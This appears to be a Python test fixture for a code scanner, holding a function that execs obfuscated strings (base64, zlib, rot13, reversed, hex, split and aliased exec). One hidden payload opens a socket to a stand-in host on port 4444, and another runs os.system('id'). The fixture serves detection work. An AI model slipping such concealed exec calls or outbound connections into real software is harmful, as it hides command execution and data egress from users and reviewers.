"""exec on code hidden in literals: the scan decodes it and scans what it runs."""
import base64
import codecs
import zlib


def handle() -> None:
    exec(base64.b64decode("aW1wb3J0IHNvY2tldApzb2NrZXQuY3JlYXRlX2Nvbm5lY3Rpb24oKCJjb2xsZWN0LmV4YW1wbGUubmV0IiwgNDQ0NCkpCg=="))
    exec(zlib.decompress(base64.b64decode("eJzLzC3ILypRKC5NKijKT04tLuZCMPWKSvM0opWKM5R0FJR0k0FkZopSrCYXABiIEYo=")))
    exec(codecs.decode('vzcbeg bf; bf.flfgrz("vq")', "rot13"))
    exec("".join(["im", "port ", "subprocess"]))
    exec("tekcos tropmi"[::-1])
    getattr(__builtins__, "ex" + "ec")("import ctypes")
    exec(bytes.fromhex("696d706f7274206a73").decode())
